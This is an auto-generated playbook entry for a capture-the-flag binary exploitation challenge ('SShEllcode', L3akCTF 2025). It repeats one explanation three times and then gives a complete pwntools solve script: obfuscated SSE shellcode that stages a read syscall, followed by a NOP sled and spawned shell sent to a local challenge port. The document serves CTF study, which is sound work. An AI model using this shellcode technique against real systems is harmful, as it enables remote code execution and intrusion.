# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F3F954379BF94454`
> Repository: L3AK-TEAM/L3akCTF-2025-public
> Original path: pwn/SShEllcode/solution/solve.py
> Source: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/pwn/SShEllcode/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** L 3 AkCTF 2025 Public
**Difficulty:** 

## Description

Basically we abuse the fact that \x00\x00 disassembles to add    BYTE PTR [eax],al this allows us to do a memory access to a byte after the end of the shellcode so the solution is to set up registers and write a push instruction using the byte write the push then writes 8 more bytes which is enough to do a read syscall the rest is just trivial shellcoding to get a shell

## Concept

Basically we abuse the fact that \x00\x00 disassembles to add    BYTE PTR [eax],al this allows us to do a memory access to a byte after the end of the shellcode so the solution is to set up registers and write a push instruction using the byte write the push then writes 8 more bytes which is enough to do a read syscall the rest is just trivial shellcoding to get a shell

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

Basically we abuse the fact that \x00\x00 disassembles to add    BYTE PTR [eax],al this allows us to do a memory access to a byte after the end of the shellcode so the solution is to set up registers and write a push instruction using the byte write the push then writes 8 more bytes which is enough to do a read syscall the rest is just trivial shellcoding to get a shell

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
from pwn import *
context.arch = 'amd64'

# Basically we abuse the fact that \x00\x00 disassembles to 
# add    BYTE PTR [eax],al
# this allows us to do a memory access to a byte after the end of the shellcode
# so the solution is to set up registers and write a push instruction using the byte write
# the push then writes 8 more bytes which is enough to do a read syscall
# the rest is just trivial shellcoding to get a shell

payload = asm("""pxor xmm0, xmm0
movq rdi, xmm0
pcmpeqd xmm1, xmm1
pslld   xmm1, 31
psrld   xmm1, 3
pxor xmm0, xmm1
psrld   xmm1, 3
pxor xmm0, xmm1
psrld   xmm1, 1
pxor xmm0, xmm1
psrld   xmm1, 3
pxor xmm0, xmm1
psrld   xmm1, 1
pxor xmm0, xmm1
psrld   xmm1, 2
pxor xmm0, xmm1
psrld   xmm1, 1
pxor xmm0, xmm1
psrld   xmm1, 1
pxor xmm0, xmm1
movd esi, xmm0
psrld   xmm1,7
pxor xmm0, xmm1
movd esp, xmm0
pxor xmm0, xmm1
psrld   xmm1,1
pxor xmm0, xmm1
psrld   xmm1,1
pxor xmm0, xmm1
psrld   xmm1,1
pxor xmm0, xmm1
psrld   xmm1,4
pxor xmm0, xmm1
psrld   xmm1,1
pxor xmm0, xmm1
movd eax, xmm0
pxor xmm0, xmm0
psrld   xmm1,1
pxor xmm0, xmm1
pslld   xmm1,4
pxor xmm0, xmm1
pslld   xmm1,1
pxor xmm0, xmm1
pslld   xmm1,9
pxor xmm0, xmm1
pslld   xmm1,1
pxor xmm0, xmm1
pslld   xmm1,1
pxor xmm0, xmm1
pslld   xmm1,1
pxor xmm0, xmm1
pslld   xmm1,1
pxor xmm0, xmm1
pslld   xmm1,1
pxor xmm0, xmm1
pslld   xmm1,5
pxor xmm0, xmm1
pslld   xmm1,2
pxor xmm0, xmm1
pslld   xmm1,1
psllq xmm0, 32
psrlq xmm0, 24
movq rdx, xmm0
psrld  xmm1,0x7
""") + asm("pxor xmm0, xmm0") * 40

p = remote('localhost', 5000)
p.sendline(payload.hex())
sleep(1)
p.send(b'\x90'*0x210 + asm(shellcraft.sh()))
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `L3AK-TEAM/L3akCTF-2025-public`
- Path: `pwn/SShEllcode/solution/solve.py`
- Commit: `74f9e7c5868af009e76839ef874aa7746c4d145d`
- URL: https://github.com/L3AK-TEAM/L3akCTF-2025-public/blob/74f9e7c5868af009e76839ef874aa7746c4d145d/pwn/SShEllcode/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
